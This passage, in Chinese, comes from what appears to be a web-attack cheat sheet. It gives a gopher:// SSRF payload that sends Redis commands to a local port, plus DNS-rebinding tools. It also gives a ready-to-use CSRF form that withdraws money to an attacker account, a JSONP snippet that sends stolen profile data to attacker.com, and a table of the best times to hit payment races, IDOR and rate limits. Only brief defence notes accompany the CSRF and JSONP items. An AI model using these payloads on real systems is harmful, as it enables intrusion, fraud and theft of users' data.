gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aping%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$ ...
```

用 `gopherus` 生成（https://github.com/tarunkant/Gopherus）。

### 16.6 SSRF — DNS 重绑定绕过

如果服务端先解析一次 URL 并对解析出的 IP 做校验，但稍后
再单独发起获取，就把你的域名指向一个 TTL=0、在 `1.2.3.4`（通过校验）
与 `127.0.0.1`（攻击目标）之间来回切换的记录。

工具：
- `python3 -m http.server` 配合基于 `socat` 的 DNS 服务器
- `https://lock.cmpxchg8b.com/rebinder.html`（在线生成器）
- `whonow`：https://github.com/brannondorsey/whonow

### 16.7 CSRF — 自动提交表单模板

```html
<!DOCTYPE html>
<html><body>
<form id=f action="https://target/api/withdraw" method="POST"
      enctype="application/x-www-form-urlencoded">
  <input name="amount" value="999999">
  <input name="to_account" value="attacker_account">
</form>
<script>document.getElementById('f').submit();</script>
</body></html>
```

如果受害者已登录 `target` 并访问了此页面（通过 `<iframe>` 或
钓鱼），请求就会携带其 Cookie 发出。防御：SameSite=Lax/Strict
Cookie + Anti-CSRF token + Origin/Referer 校验。

### 16.8 JSONP 作为读取原语

```html
<script src="https://target.com/api/user/profile?callback=stealUserProfile"></script>
<script>
function stealUserProfile(data) {
  navigator.sendBeacon("https://attacker.com/log", JSON.stringify(data));
}
</script>
```

如果 JSONP 端点返回敏感用户数据，并且接受任意
callback 名称而不校验来源，那么每个访问 attacker.com 的用户
都会泄露自己的资料。防御：不要通过 JSONP 返回敏感数据；如果
必须使用，把 callback 函数名限制在白名单内，并要求
Origin / Referer。

---

## 17. 复现窗口 — 各类缺陷何时可触发

| 缺陷类别 | 最佳测试窗口 | 原因 |
|-----------|---------------------|-----|
| 支付 / 优惠券竞态 | 本地时间 03:00–05:00 | 正常流量更低，RDS/Redis 争用更少，竞态窗口更宽 |
| 价格 × 数量的整数溢出 | 发布之后（可获取发布说明时） | 新 SKU / 新流程常常遗漏上限保护 |
| 验证码频率限制 | 任意时间，但突发 ≤ 30s | 多数限流器使用 60s 滑动窗口；30s 突发可通过 |
| 全新 IDOR | 功能上线后的前 24 小时 | 组织级 RBAC 很少及时审计新端点 |
| 文件上传竞态 | 刚好在非高峰 AV 扫描窗口之后 | 扫描器负载高、未运行，文件停留更久 |
| 云资产上的 SSRF | 任意时间 | 元数据端点不休息 |

当目标存在变更控制窗口（银行、电信运营商）时，记录 JS bundle 的
`Last-Modified`，并在每次推送 48 小时后重新测试。
